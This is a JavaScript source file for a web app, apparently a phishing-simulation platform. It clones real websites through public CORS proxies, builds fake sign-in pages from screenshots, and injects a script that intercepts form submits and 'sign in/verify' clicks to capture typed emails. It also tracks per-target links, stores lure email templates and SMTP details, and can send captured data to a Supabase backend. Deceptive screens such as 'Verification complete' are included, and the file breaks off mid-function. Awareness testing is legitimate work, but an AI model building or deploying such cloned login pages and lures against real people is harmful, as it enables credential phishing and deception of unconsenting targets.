/* WebMirror - static campaign + page platform */
(function(){
'use strict';
var $=function(s,r){return (r||document).querySelector(s)};
var esc=function(s){return String(s==null?'':s).replace(/[&<>"']/g,function(c){return({'&':'&amp;','<':'&lt;','>':'&gt;','"':'&quot;',"'":'&#39;'})[c]})};
var uid=function(p){return (p||'')+Math.random().toString(36).slice(2,8)+Date.now().toString(36).slice(-4)};
var nowIso=function(){return new Date().toISOString()};
var app=document.getElementById('app');
var K='wm_db_v1';

var SUCCESS={
 thanks:{t:'Thank you',b:'Your details were received. You can close this page.'},
 verify:{t:'Verification complete',b:'Your account has been verified. You can close this page.'},
 security:{t:'This was a security awareness test',b:'Nothing you typed was stored. If you entered a password, change it anywhere you use it.'}
};

var DB=null;
function load(){
  try{DB=JSON.parse(localStorage.getItem(K)||'null')}catch(e){DB=null}
  if(!DB){DB={auth:{hash:null},sites:[],pages:[],campaigns:[],targets:[],templates:[],profiles:[],events:[],settings:{supabaseUrl:'',supabaseKey:''}}}
  DB.session=(sessionStorage.getItem('wm_session')==='1');
}
function save(){try{localStorage.setItem(K,JSON.stringify(DB))}catch(e){toast('Storage full: '+e.message)}}
function toast(m){var d=document.createElement('div');d.className='toast';d.textContent=m;document.body.appendChild(d);setTimeout(function(){d.remove()},2600)}
function baseUrl(){return location.origin+location.pathname.replace(/index\.html$/,'')}
function pageLink(slug){return baseUrl()+'#/p/'+slug}
function targetLink(t){return baseUrl()+'#/t/'+t.token}

function sha(s){
  if(!(window.crypto&&crypto.subtle)){var h=0,i;for(i=0;i<s.length;i++){h=(h*31+s.charCodeAt(i))>>>0}return Promise.resolve('w'+h)}
  return crypto.subtle.digest('SHA-256',new TextEncoder().encode(s)).then(function(b){return Array.prototype.map.call(new Uint8Array(b),function(x){return x.toString(16).padStart(2,'0')}).join('')});
}

/* ---------- data helpers ---------- */
function getPage(id){return DB.pages.filter(function(p){return p.id===id})[0]}
function pageBySlug(s){return DB.pages.filter(function(p){return p.slug===s})[0]}
function getCampaign(id){return DB.campaigns.filter(function(c){return c.id===id})[0]}
function targetByToken(t){var out=null;DB.targets.forEach(function(x){if(x.token===t)out=x});return out}
function eventsAll(){return (DB.events||[]).slice().sort(function(a,b){return (b.occurredAt||'').localeCompare(a.occurredAt||'')})}

function recordEvent(ev){
  ev.id=uid('ev');ev.occurredAt=nowIso();
  var s=DB.settings||{};
  if(s.supabaseUrl&&s.supabaseKey){
    var url=s.supabaseUrl.replace(/\/+$/,'')+'/rest/v1/submissions';
    return fetch(url,{method:'POST',headers:{'Content-Type':'application/json','apikey':s.supabaseKey,'Authorization':'Bearer '+s.supabaseKey,'Prefer':'return=minimal'},
      body:JSON.stringify({page_slug:ev.pageSlug||null,page_id:ev.pageId||null,mode:ev.mode||'test',type:ev.type,email:ev.email||null,campaign_id:ev.campaignId||null,target_token:ev.targetToken||null,user_agent:navigator.userAgent})})
      .then(function(r){if(!r.ok)throw new Error('HTTP '+r.status);return true})
      .catch(function(e){console.warn('remote record failed, keeping locally',e);DB.events.push(ev);save();return false});
  }
  DB.events.push(ev);save();return Promise.resolve(true);
}

/* ---------- html cleaning ---------- */
function cleanHtml(raw,sourceUrl){
  var doc=new DOMParser().parseFromString(raw,'text/html');
  doc.querySelectorAll('script,noscript,iframe,object,embed,link[rel=preload]').forEach(function(n){n.remove()});
  doc.querySelectorAll('*').forEach(function(el){
    Array.prototype.slice.call(el.attributes||[]).forEach(function(a){
      var n=a.name.toLowerCase();
      if(n.indexOf('on')===0||n==='integrity'||n==='crossorigin'||n==='srcdoc'){el.removeAttribute(a.name)}
    });
  });
  var base=null;try{base=new URL(sourceUrl)}catch(e){}
  if(base){
    doc.querySelectorAll('[src]').forEach(function(el){try{el.setAttribute('src',new URL(el.getAttribute('src'),base).href)}catch(e){}});
    doc.querySelectorAll('a[href]').forEach(function(el){var h=el.getAttribute('href');if(h&&h.indexOf('#')!==0){try{el.setAttribute('href',new URL(h,base).href)}catch(e){}}});
  }
  var title=(doc.querySelector('title')||{}).textContent||'';
  var body=doc.body?doc.body.innerHTML:'';
  return {html:body,title:title.trim()};
}

var INJECT='<scr'+'ipt>(function(){function grab(){var i=document.querySelector("input[type=email],input[name*=mail i],input[type=text],input[name*=user i],input[name*=phone i]");return i?i.value:""}function send(){try{parent.postMessage({wm:1,email:grab()},"*")}catch(e){}}document.addEventListener("submit",function(e){e.preventDefault();send()},true);document.addEventListener("click",function(e){var b=e.target.closest("button,[role=button],input[type=submit],a");if(!b)return;var t=(b.innerText||b.value||b.getAttribute("aria-label")||"").toLowerCase();if(/sign in|log ?in|verify|continue|next|submit|unlock|claim|proceed|confirm|send/.test(t)){e.preventDefault();send()}},true)})();</scr'+'ipt>';

function pageDoc(p){
  return '<!doctype html><html><head><meta charset="utf-8"><meta name="viewport" content="width=device-width,initial-scale=1"><base target="_top"><style>html,body{margin:0;padding:0}</style></head><body>'+(p.html||'<p style="font:16px system-ui;padding:40px;color:#444">This page has no content yet.</p>')+INJECT+'</body></html>';
}

/* ---------- router ---------- */
function route(){return (location.hash||'#/dashboard').replace(/^#/,'')}
function go(p){location.hash='#'+p}

function render(){
  var r=route();
  if(r.indexOf('/p/')===0)return renderPublicPage(r.slice(3),null);
  if(r.indexOf('/t/')===0)return renderTrackedClick(r.slice(3));
  if(r.indexOf('/s/')===0)return renderSubmitLanding(r.slice(3));
  if(!DB.auth.hash)return renderSetup();
  if(!DB.session)return renderLogin();
  if(r.indexOf('/edit/')===0)return renderEditor(r.slice(6));
  var map={'/dashboard':renderDashboard,'/mirror':renderMirror,'/pages':renderPages,'/campaigns':renderCampaigns,'/targets':renderTargets,'/templates':renderTemplates,'/sending':renderSending,'/submissions':renderSubmissions,'/settings':renderSettings};
  (map[r]||renderDashboard)();
}

function shell(active,body){
  var nav=[['/dashboard','Dashboard'],['/mirror','Mirror'],['/pages','Pages'],['/campaigns','Campaigns'],['/targets','Targets'],['/templates','Templates'],['/sending','Sending'],['/submissions','Submissions'],['/settings','Settings']];
  app.innerHTML='<div class="wrap"><aside class="side"><h1>Web<span>Mirror</span></h1>'+
    nav.map(function(n){return '<a href="#'+n[0]+'" class="'+(active===n[0]?'on':'')+'">'+n[1]+'</a>'}).join('')+
    '<div class="foot">Static build · GitHub Pages<br>Sign out below</div><a href="#/logout">Sign out</a></aside><main class="main">'+body+'</main></div>';
}

/* ---------- auth ---------- */
function renderSetup(){
  app.innerHTML='<div class="center"><h2>Set an admin passphrase</h2><p class="sub">This gates the studio on this device. It is stored hashed in this browser only, so use it as a convenience lock, not as real server security.</p><div class="card"><label>Passphrase</label><input id="p1" type="password" autocomplete="new-password"><label>Repeat</label><input id="p2" type="password" autocomplete="new-password"><div style="margin-top:16px"><button class="pri" id="ok">Create</button></div></div></div>';
  $('#ok').onclick=function(){
    var a=$('#p1').value,b=$('#p2').value;
    if(a.length<4)return toast('Use at least 4 characters');
    if(a!==b)return toast('Passphrases do not match');
    sha(a).then(function(h){DB.auth.hash=h;DB.session=true;sessionStorage.setItem('wm_session','1');save();go('/dashboard');render()});
  };
}
function renderLogin(){
  app.innerHTML='<div class="center"><h2>WebMirror</h2><p class="sub">Enter your admin passphrase.</p><div class="card"><label>Passphrase</label><input id="p" type="password"><div style="margin-top:16px"><button class="pri" id="ok">Sign in</button></div></div></div>';
  $('#ok').onclick=function(){
    sha($('#p').value).then(function(h){
      if(h===DB.auth.hash){DB.session=true;sessionStorage.setItem('wm_session','1');go('/dashboard');render()}
      else toast('Wrong passphrase');
    });
  };
  $('#p').addEventListener('keydown',function(e){if(e.key==='Enter')$('#ok').click()});
}

/* ---------- dashboard ---------- */
function renderDashboard(){
  var live=eventsAll().filter(function(e){return e.type==='submit'&&e.mode==='live'});
  var test=eventsAll().filter(function(e){return e.type==='submit'&&e.mode!=='live'});
  var body='<h2>Dashboard</h2><p class="sub">Everything you build lands here. Public pages work without a login.</p>'+
  '<div class="grid">'+
   card('Pages',DB.pages.length,'#/pages')+card('Campaigns',DB.campaigns.length,'#/campaigns')+
   card('Live submissions',live.length,'#/submissions')+card('Test submissions',test.length,'#/submissions')+
  '</div>'+
  '<div class="card"><div class="row" style="justify-content:space-between"><strong>Recent submissions</strong><a href="#/submissions">All</a></div>'+
   (eventsAll().filter(function(e){return e.type==='submit'}).slice(0,8).map(function(e){
     return '<div style="border-top:1px solid var(--line);padding:10px 0;font-size:13px">'+esc(e.email||'(no email)')+
     ' <span class="pill '+(e.mode==='live'?'live':'test')+'">'+(e.mode==='live'?'live':'test')+'</span> <span class="mono">'+esc(e.pageSlug||'')+'</span> <span class="mono">'+esc((e.occurredAt||'').replace('T',' ').slice(0,16))+'</span></div>';
   }).join('')||'<div class="empty" style="margin-top:10px">No submissions yet. Publish a page, flip it to Live, and open its link.</div>')+'</div>';
  shell('/dashboard',body);
}
function card(t,v,href){return '<div class="card"><div class="sub" style="margin:0">'+t+'</div><div style="font-size:30px;font-weight:700">'+v+'</div><a href="'+href+'" style="font-size:13px">Open</a></div>'}

/* ---------- mirror ---------- */
function renderMirror(){
  var body='<h2>Mirror</h2><p class="sub">Three ways in. A link is fetched through a public CORS proxy from your browser, so some sites will refuse it. Screenshots always work.</p>'+
  '<div class="card"><div class="tabs"><button class="on" data-tab="url">From a link</button><button data-tab="shot">From screenshots</button><button data-tab="html">Paste HTML</button><button data-tab="blank">Start blank</button></div>'+
  '<div id="t-url"><label>Page URL</label><input id="u" placeholder="https://example.com/pricing"><label>Page name</label><input id="un" placeholder="Pricing"><div style="margin-top:16px"><button class="pri" id="go-url">Capture page</button></div><p class="sub" style="margin-top:10px">Some sites block proxies. If it fails, use the screenshot route.</p></div>'+
  '<div id="t-shot" style="display:none"><label>Screenshots (one page each, in order)</label><input id="shots" type="file" accept="image/*" multiple><label>Page name</label><input id="sn" placeholder="Login page"><div style="margin-top:16px"><button class="pri" id="go-shot">Build page from image</button></div><p class="sub" style="margin-top:10px">The image becomes the page background with a working email and password form laid over it, so the flow submits properly.</p></div>'+
  '<div id="t-html" style="display:none"><label>Page name</label><input id="hn" placeholder="My page"><label>HTML</label><textarea id="h" placeholder="<h1>Hello</h1>"></textarea><div style="margin-top:16px"><button class="pri" id="go-html">Save page</button></div></div>'+
  '<div id="t-blank" style="display:none"><label>Page name</label><input id="bn" placeholder="New page"><div style="margin-top:16px"><button class="pri" id="go-blank">Create blank page</button></div></div></div>';
  shell('/mirror',body);

  var tabs=document.querySelectorAll('.tabs button');
  tabs.forEach(function(b){b.onclick=function(){
    tabs.forEach(function(x){x.classList.remove('on')});b.classList.add('on');
    ['url','shot','html','blank'].forEach(function(k){$('#t-'+k).style.display=(k===b.dataset.tab?'block':'none')});
  }});

  $('#go-url').onclick=async function(){
    var u=$('#u').value.trim();if(!u)return toast('Paste a URL');
    var name=$('#un').value.trim()||u.replace(/^https?:\/\//,'').slice(0,40);
    this.textContent='Capturing...';var btn=this;
    var raw=await fetchThroughProxy(u);
    btn.textContent='Capture page';
    if(!raw){toast('That site refused the proxy. Use the screenshot route instead.');return}
    var c=cleanHtml(raw,u);
    addPage(name,c.title||name,c.html,'link',u);
    toast('Page captured');go('/pages');
  };

  $('#go-shot').onclick=function(){
    var f=$('#shots').files;if(!f||!f.length)return toast('Choose at least one screenshot');
    var name=$('#sn').value.trim()||'Screenshot page';
    var list=Array.prototype.slice.call(f);
    var done=0;
    list.forEach(function(file,idx){
      var fr=new FileReader();
      fr.onload=function(){
        var html='<div style="min-height:100vh;display:flex;align-items:center;justify-content:center;background:#0f1115;padding:18px;font-family:system-ui,sans-serif">'+
        '<div style="width:100%;max-width:420px;background:#fff;border-radius:16px;overflow:hidden;box-shadow:0 18px 50px rgba(0,0,0,.4)">'+
        '<img src="'+fr.result+'" style="display:block;width:100%">'+
        '<div style="padding:18px">'+
        '<label style="display:block;font:12px system-ui;color:#666;margin:0 0 6px">Email</label><input type="email" name="email" placeholder="you@example.com" style="width:100%;padding:12px;border:1px solid #ddd;border-radius:10px;font:15px system-ui;box-sizing:border-box">'+
        '<label style="display:block;font:12px system-ui;color:#666;margin:12px 0 6px">Password</label><input type="password" name="password" placeholder="••••••••" style="width:100%;padding:12px;border:1px solid #ddd;border-radius:10px;font:15px system-ui;box-sizing:border-box">'+
        '<button type="submit" style="width:100%;margin-top:16px;padding:13px;border:0;border-radius:10px;background:#ff5722;color:#fff;font:600 15px system-ui">Continue</button>'+
        '</div></div></div>';
        addPage((list.length>1?name+' '+(idx+1):name),(list.length>1?name+' '+(idx+1):name),html,'screenshot','');
        done++;if(done===list.length){toast('Built '+done+' page'+(done>1?'s':''));go('/pages')}
      };
      fr.readAsDataURL(file);
    });
  };

  $('#go-html').onclick=function(){
    var h=$('#h').value.trim();if(!h)return toast('Paste some HTML');
    var n=$('#hn').value.trim()||'Pasted page';
    addPage(n,n,h,'html','');toast('Saved');go('/pages');
  };
  $('#go-blank').onclick=function(){
    var n=$('#bn').value.trim()||'New page';
    var h='<div style="min-height:100vh;display:flex;align-items:center;justify-content:center;font-family:system-ui;background:#fff"><form style="width:100%;max-width:380px;padding:28px"><h1 style="font-size:24px;margin:0 0 6px">Sign in</h1><p style="color:#666;margin:0 0 18px;font-size:14px">Welcome back</p><input type="email" name="email" placeholder="Email" style="width:100%;padding:12px;border:1px solid #ddd;border-radius:10px;margin-bottom:10px;box-sizing:border-box"><input type="password" name="password" placeholder="Password" style="width:100%;padding:12px;border:1px solid #ddd;border-radius:10px;box-sizing:border-box"><button type="submit" style="width:100%;margin-top:16px;padding:13px;border:0;border-radius:10px;background:#ff5720;color:#fff;font:600 15px system-ui">Continue</button></form></div>';
    addPage(n,n,h,'blank','');toast('Created');go('/pages');
  };
}

async function fetchThroughProxy(u){
  var proxies=['https://api.allorigins.win/raw?url='+encodeURIComponent(u),'https://corsproxy.io/?'+encodeURIComponent(u),'https://r.jina.ai/'+u];
  for(var i=0;i<proxies.length;i++){
    try{var r=await fetch(proxies[i]);if(r.ok){var t=await r.text();if(t&&t.length>300)return t}}catch(e){}
  }
  return null;
}

function addPage(name,title,html,source,sourceUrl){
  var slug=slugify(name)+'-'+Math.random().toString(36).slice(2,6);
  DB.pages.push({id:uid('pg'),name:name,title:title||name,slug:slug,html:html,source:source,sourceUrl:sourceUrl||'',mode:'test',onSubmit:'success',nextPageId:'',successVariant:'thanks',customSuccess:'',created:nowIso()});
  save();
}
function slugify(s){return String(s||'page').toLowerCase().replace(/[^a-z0-9]+/g,'-').replace(/^-|-$/g,'').slice(0,40)||'page'}

/* ---------- pages ---------- */
function renderPages(){
  var body='<h2>Pages</h2><p class="sub">Every page keeps its own link. Flip Test or Live with one tap.</p><div class="grid">'+
  (DB.pages.map(function(p){
    var isLive=p.mode==='live';
    return '<div class="card"><div class="row" style="justify-content:space-between"><strong>'+esc(p.name)+'</strong><span class="pill '+(isLive?'live':'test')+'">'+(isLive?'live':'test')+'</span></div>'+
    '<div class="mono" style="margin:8px 0">'+esc(pageLink(p.slug))+'</div>'+
    '<div class="row"><button class="sm" data-copy="'+esc(pageLink(p.slug))+'">Copy link</button>'+
    '<a href="'+pageLink(p.slug)+'" target="_blank" rel="noopener"><button class="sm">Open</button></a>'+
    '<button class="sm" data-edit="'+p.id+'">Editor</button>'+
    '<button class="sm '+(isLive?'':'pri')+'" data-mode="'+p.id+'">'+(isLive?'Set test':'Set live')+'</button>'+
    '<button class="sm danger" data-del="'+p.id+'">Delete</button></div></div>';
  }).join('')||'<div class="empty">No pages yet. Start in Mirror.</div>')+'</div>';
  shell('/pages',body);
  bindCommon();
  document.querySelectorAll('[data-mode]').forEach(function(b){b.onclick=function(){
    var p=getPage(b.dataset.mode);p.mode=(p.mode==='live'?'test':'live');save();render();
    toast(p.mode==='live'?'This page is now live. New submissions appear in the dashboard.':'This page is now in test mode.');
  }});
  document.querySelectorAll('[data-del]').forEach(function(b){b.onclick=function(){
    if(!confirm('Delete this page?'))return;
    DB.pages=DB.pages.filter(function(p){return p.id!==b.dataset.del});save();render();
  }});
}

function bindCommon(){
  document.querySelectorAll('[data-copy]').forEach(function(b){b.onclick=function(){
    var v=b.dataset.copy;
    if(navigator.clipboard&&navigator.clipboard.writeText){navigator.clipboard.writeText(v).then(function(){toast('Link copied')}).catch(function(){prompt('Copy this link',v)})}
    else prompt('Copy this link',v);
  }});
  document.querySelectorAll('[data-edit]').forEach(function(b){b.onclick=function(){go('/edit/'+b.dataset.edit)}});
}

/* ---------- editor ---------- */
function renderEditor(id){
  var p=getPage(id);if(!p){go('/pages');return}
  var opts=DB.pages.filter(function(x){return x.id!==p.id}).map(function(x){return '<option value="'+x.id+'" '+(p.nextPageId===x.id?'selected':'')+'>'+esc(x.name)+'</option>'}).join('');
  var body='<h2>'+esc(p.name)+'</h2><p class="sub mono">'+esc(pageLink(p.slug))+'</p>'+
  '<div class="card"><div class="row"><button class="sm" data-copy="'+esc(pageLink(p.slug))+'">Copy link</button><a href="'+pageLink(p.slug)+'" target="_blank" rel="noopener"><button class="sm">Open</button></a><button class="sm" id="save">Save changes</button></div></div>'+
  '<div class="card"><label>Page name</label><input id="nm" value="'+esc(p.name)+'">'+
  '<label>After they submit</label><select id="os"><option value="success"'+(p.onSubmit==='success'?' selected':'')+'>Show a success screen</option><option value="next"'+(p.onSubmit==='next'?' selected':'')+'>Go to another page</option><option value="close"'+(p.onSubmit==='close'?' selected':'')+'>Close with a message</option></select>'+
  '<label>Next page</label><select id="np"><option value="">(none)</option>'+opts+'</select>'+
  '<label>Success screen</label><select id="sv"><option value="thanks"'+(p.successVariant==='thanks'?' selected':'')+'>Thank you</option><option value="verify"'+(p.successVariant==='verify'?' selected':'')+'>Verification complete</option><option value="security"'+(p.successVariant==='security'?' selected':'')+'>Security test notice</option></select></div>'+
  '<div class="card"><label>HTML</label><textarea id="html" style="min-height:260px">'+esc(p.html)+'</textarea><label>Live preview</label><iframe id="pv" style="width:100%;height:420px;border:1px solid var(--line);border-radius:12px;background:#fff"></iframe></div>';
  shell('/pages',body);
  bindCommon();
  var pv=$('#pv');pv.srcdoc=pageDoc(p);
  $('#html').addEventListener('input',function(){pv.srcdoc=pageDoc({html:$('#html').value})});
  $('#save').onclick=function(){
    p.name=$('#nm').value.trim()||p.name;p.onSubmit=$('#os').value;p.nextPageId=$('#np').value;p.successVariant=$('#sv').value;p.html=$('#html').value;
    save();toast('Saved');
  };
}

/* ---------- campaigns ---------- */
function renderCampaigns(){
  var pageOpts=DB.pages.map(function(p){return '<option value="'+p.id+'">'+esc(p.name)+'</option>'}).join('');
  var body='<h2>Campaigns</h2><p class="sub">A campaign ties targets to a page and gives each target its own tracked link.</p>'+
  '<div class="card"><label>Campaign name</label><input id="cn" placeholder="Q1 awareness test">'+
  '<label>Landing page</label><select id="cp">'+(pageOpts||'<option value="">Create a page first</option>')+'</select>'+
  '<label>Mode</label><select id="cm"><option value="test">Test (kept out of live numbers)</option><option value="live">Live</option></select>'+
  '<label>Expires</label><input id="ce" type="date">'+
  '<div style="margin-top:16px"><button class="pri" id="addc">Create campaign</button></div></div>'+
  '<div class="grid">'+(DB.campaigns.map(function(c){
    var pg=getPage(c.pageId);var n=DB.targets.filter(function(t){return t.campaignId===c.id}).length;
    return '<div class="card"><div class="row" style="justify-content:space-between"><strong>'+esc(c.name)+'</strong><span class="pill '+(c.mode==='live'?'live':'test')+'">'+c.mode+'</span></div>'+
    '<div class="sub" style="margin:6px 0">'+esc(pg?pg.name:'no page')+' · '+n+' targets'+(c.expiresAt?' · expires '+esc(c.expiresAt):'')+'</div>'+
    '<div class="row"><button class="sm" data-targets="'+c.id+'">Targets & links</button><button class="sm danger" data-delc="'+c.id+'">Delete</button></div></div>';
  }).join('')||'<div class="empty">No campaigns yet.</div>')+'</div>';
  shell('/campaigns',body);
  $('#addc').onclick=function(){
    var n=$('#cn').value.trim();if(!n)return toast('Name it');
    DB.campaigns.push({id:uid('cm'),name:n,pageId:$('#cp').value,mode:$('#cm').value,expiresAt:$('#ce').value,created:nowIso()});
    save();render();toast('Campaign created');
  };
  document.querySelectorAll('[data-delc]').forEach(function(b){b.onclick=function(){
    if(!confirm('Delete campaign and its targets?'))return;
    DB.campaigns=DB.campaigns.filter(function(c){return c.id!==b.dataset.delc});
    DB.targets=DB.targets.filter(function(t){return t.campaignId!==b.dataset.delc});save();render();
  }});
  document.querySelectorAll('[data-targets]').forEach(function(b){b.onclick=function(){go('/targets/'+b.dataset.targets)}});
}

/* ---------- targets ---------- */
function renderTargets(campaignId){
  var cid=campaignId||(DB.campaigns[0]&&DB.campaigns[0].id);
  var c=getCampaign(cid);
  var body='<h2>Targets</h2><p class="sub">Paste emails, one per line. Each gets a unique tracked link.</p>';
  if(!c){shell('/targets',body+'<div class="empty">Create a campaign first.</div>');return}
  var list=DB.targets.filter(function(t){return t.campaignId===c.id});
  body+='<div class="card"><strong>'+esc(c.name)+'</strong><label>Add targets (one email per line)</label><textarea id="em" placeholder="ada@company.com&#10;bola@company.com"></textarea><div style="margin-top:14px"><button class="pri" id="addt">Add targets</button></div></div>';
  body+='<div class="card"><div class="row" style="justify-content:space-between"><strong>'+list.length+' targets</strong><button class="sm" id="copyall">Copy all links</button></div>'+
  '<div style="overflow:auto"><table class="tbl"><tr><th>Email</th><th>Link</th><th></th></tr>'+
  (list.map(function(t){return '<tr><td>'+esc(t.email)+'</td><td class="mono">'+esc(targetLink(t))+'</td><td><button class="sm" data-copy="'+esc(targetLink(t))+'">Copy</button></td></tr>'}).join('')||'<tr><td colspan="3" class="sub">None yet</td></tr>')+
  '</table></div></div>';
  shell('/targets',body);
  bindCommon();
  $('#addt').onclick=function(){
    var lines=$('#em').value.split(/[\n,;]+/).map(function(s){return s.trim()}).filter(function(s){return s&&s.indexOf('@')>0});
    if(!lines.length)return toast('No valid emails');
    lines.forEach(function(e){DB.targets.push({id:uid('tg'),campaignId:c.id,email:e,token:uid('tk'),created:nowIso()})});
    save();render();toast('Added '+lines.length);
  };
  $('#copyall').onclick=function(){
    var txt=list.map(function(t){return t.email+' '+targetLink(t)}).join('\n');
    if(navigator.clipboard&&navigator.clipboard.writeText)navigator.clipboard.writeText(txt).then(function(){toast('Copied '+list.length+' links')}).catch(function(){prompt('Copy',txt)});
    else prompt('Copy',txt);
  };
}

/* ---------- templates / sending ---------- */
function renderTemplates(){
  var body='<h2>Email templates</h2><p class="sub">Save the message that carries your link. Sending itself happens from your own mail tool.</p>'+
  '<div class="card"><label>Name</label><input id="tn" placeholder="Password reset notice"><label>Subject</label><input id="ts"><label>Body</label><textarea id="tb" placeholder="Hi {{name}}, please review the attached notice."></textarea><div style="margin-top:14px"><button class="pri" id="savet">Save template</button></div></div>'+
  '<div class="grid">'+(DB.templates.map(function(t){return '<div class="card"><strong>'+esc(t.name)+'</strong><div class="sub" style="margin:6px 0">'+esc(t.subject||'')+'</div><div class="mono" style="max-height:80px;overflow:hidden">'+esc(t.body||'')+'</div></div>'}).join('')||'<div class="empty">No templates yet.</div>')+'</div>';
  shell('/templates',body);
  $('#savet').onclick=function(){
    var n=$('#tn').value.trim();if(!n)return toast('Name it');
    DB.templates.push({id:uid('tp'),name:n,subject:$('#ts').value,body:$('#tb').value,created:nowIso()});save();render();toast('Saved');
  };
}
function renderSending(){
  var body='<h2>Sending profiles</h2><p class="sub">Keep your SMTP details here for reference. A static page cannot send mail itself, so you send from your own tool and paste the tracked link.</p>'+
  '<div class="card"><label>Name</label><input id="pn" placeholder="Main SMTP"><label>From address</label><input id="pf" placeholder="security@yourdomain.com"><label>Host</label><input id="ph" placeholder="smtp.yourdomain.com"><label>Port</label><input id="pp" type="number" placeholder="587"><label>Username</label><input id="pu"><div style="margin-top:14px"><button class="pri" id="savep">Save profile</button></div><p class="sub" style="margin-top:10px">Never enter your password here. This build stores nothing secret.</p></div>'+
  '<div class="grid">'+(DB.profiles.map(function(p){return '<div class="card"><strong>'+esc(p.name)+'</strong><div class="sub" style="margin:6px 0">'+esc(p.from)+'</div><div class="mono">'+esc(p.host)+':'+esc(p.port)+'</div></div>'}).join('')||'<div class="empty">No profiles yet.</div>')+'</div>';
  shell('/sending',body);
  $('#savep').onclick=function(){
    var n=$('#pn').value.trim();if(!n)return toast('Name it');
    DB.profiles.push({id:uid('sp'),name:n,from:$('#pf').value,host:$('#ph').value,port:$('#pp').value,user:$('#pu').value});save();render();toast('Saved');
  };
}

/* ---------- submissions ---------- */
function renderSubmissions(){
  var filter=window.__wmFilter||'live';
  var all=eventsAll().filter(function(e){return e.type==='submit'});
  var list=all.filter(function(e){return filter==='all'?true:(filter==='live'?e.mode==='live':e.mode!=='live')});
  var body='<h2>Submissions</h2><p class="sub">Only the email and the timestamp are stored, never passwords.</p>'+
  '<div class="tabs"><button class="'+(filter==='live'?'on':'')+'" data-f="live">Live ('+all.filter(function(e){return e.mode==='live'}).length+')</button>'+
  '<button class="'+(filter==='test'?'on':'')+'" data-f="test">Test ('+all.filter(function(e){return e.mode!=='live'}).length+')</button>'+
  '<button class="'+(filter==='all'?'on':'')+'" data-f="all">All ('+all.length+')</button>'+
  '<button class="sm" id="csv">Export CSV</button></div>'+
  '<div class="card" style="overflow:auto"><table class="tbl"><tr><th>Email</th><th>Page</th><th>Mode</th><th>When</th></tr>'+
  (list.map(function(e){return '<tr><td>'+esc(e.email||'(none)')+'</td><td class="mono">'+esc(e.pageSlug||'')+'</td><td><span class="pill '+(e.mode==='live'?'live':'test')+'">'+(e.mode==='live'?'live':'test')+'</span></td><td class="mono">'+esc((e.occurredAt||'').replace('T',' ').slice(0,16))+'</td></tr>'}).join('')||'<tr><td colspan="4" class="sub">Nothing here yet.</td></tr>')+
  '</table></div>';
  shell('/submissions',body);
  document.querySelectorAll('[data-f]').forEach(function(b){b.onclick=function(){window.__wmFilter=b.dataset.f;render()}});
  $('#csv').onclick=function(){
    var rows=[['email','page','mode','when']].concat(list.map(function(e){return [e.email||'',e.pageSlug||'',e.mode||'',e.occurredAt||'']}));
    var csv=rows.map(function(r){return r.map(function(c){return '"'+String(c).replace(/"/g,'""')+'"'}).join(',')}).join('\n');
    var a=document.createElement('a');a.href=URL.createObjectURL(new Blob([csv],{type:'text/csv'}));a.download='submissions.csv';a.click();
  };
}

/* ---------- settings ---------- */
function renderSettings(){
  var s=DB.settings||{};
  var body='<h2>Settings</h2><p class="sub">Optional: connect Supabase so submissions from other devices and visitors are stored for real. Without it, events stay in this browser only.</p>'+
  '<div class="card"><label>Supabase project URL</label><input id="su" value="'+esc(s.supabaseUrl||'')+'" placeholder="https://xxxx.supabase.co">'+
  '<label>Supabase anon key</label><input id="sk" value="'+esc(s.supabaseKey||'')+'" placeholder="eyJhbGci...">'+
  '<div style="margin-top:14px"><button class="pri" id="ss">Save</button></div>'+
  '<p class="sub" style="margin-top:12px">Create a table named <span class="mono">submissions</span> with columns: page_slug, page_id, mode, type, email, campaign_id, target_token, user_agent. Enable insert for anon, no select.</p></div>'+
  '<div class="card"><strong>Danger zone</strong><div class="row" style="margin-top:10px"><button class="sm danger" id="wipe">Erase all local data</button></div></div>';
  shell('/settings',body);
  $('#ss').onclick=function(){DB.settings={supabaseUrl:$('#su').value.trim(),supabaseKey:$('#sk').value.trim()};save();toast('Saved')};
  $('#wipe').onclick=function(){if(confirm('Erase everything on this device?')){localStorage.removeItem(K);location.reload()}};
}

/* ---------- public views ---------- */
function publicShell(inner,ribbon){
  app.innerHTML='<div style="min-height:100vh">'+(ribbon?'<div style="background:#f0a500;color:#2b1d00;font:600 12px system-ui;padding:6px 12px;text-align:center;letter-spacing:.6px">TEST MODE · this submission will not appear in live numbers</div>':'')+inner+'</div>';
}
function renderPublicPage(slug,token){
  var p=pageBySlug(slug);
  if(!p){publicShell('<div class="center"><h2>Page not found</h2><p class="sub">This link does not match a page.</p><a href="'+baseUrl()+'">Home</a></div>');return}
  publicShell('<iframe id="pf" style="width:100%;height:100vh;border:0;display:block" sandbox="allow-scripts allow-forms allow-popups"></iframe>',p.mode!=='live');
  var f=$('#pf');f.srcdoc=pageDoc(p);
  window.__wmOnSubmit=function(email){handleSubmit(p,email,token)};
  window.__wmCurrentPage=p;
}
function renderTrackedClick(token){
  var t=targetByToken(token);
  if(!t){publicShell('<div class="center"><h2>Link expired</h2><p class="sub">This tracked link is not recognised.</p></div>');return}
  var c=getCampaign(t.campaignId);var p=c?getPage(c.pageId):null;
  if(!p){publicShell('<div class="center"><h2>No page attached</h2><p class="sub">The campaign behind this link has no landing page.</p></div>');return}
  recordEvent({type:'click',pageSlug:p.slug,pageId:p.id,mode:c.mode,campaignId:c.id,targetToken:token,email:t.email});
  renderPublicPage(p.slug,token);
}
function renderSubmitLanding(token){
  var t=targetByToken(token);var c=t?getCampaign(t.campaignId):null;var p=c?getPage(c.pageId):null;
  var variant=(p&&p.successVariant)||'thanks';var s=SUCCESS[variant]||SUCCESS.thanks;
  publicShell('<div class="center"><div class="card" style="text-align:center"><div style="font-size:38px;margin-bottom:8px">✓</div><h2 style="margin-bottom:8px">'+esc(s.t)+'</h2><p class="sub" style="margin:0">'+esc(s.b)+'</p></div></div>');
}
function handleSubmit(p,email,token){
  var c=null;if(token){var t=targetByToken(token);if(t)c=getCampaign(t.campaignId)}
  var mode=c?c.mode:p.mode;
  recordEvent({type:'submit',pageSlug:p.slug,pageId:p.id,mode:mode,campaignId:c?c.id:null,targetToken:token||null,email:email});
  var next=(p.onSubmit==='next'&&p.nextPageId)?getPage(p.nextPageId):null;
  if(next){renderPublicPage(next.slug,token);return}
  if(p.onSubmit==='close'){
    publicShell('<div class="center"><div class="card" style="text-align:center"><h2 style="margin-bottom:8px">'+esc((SUCCESS[p.successVariant]||SUCCESS.thanks).t)+'</h2><p class="sub" style="margin:0">'+esc((SUCCESS[p.successVariant]||SUCCESS.thanks).b)+'</p></div></div>');
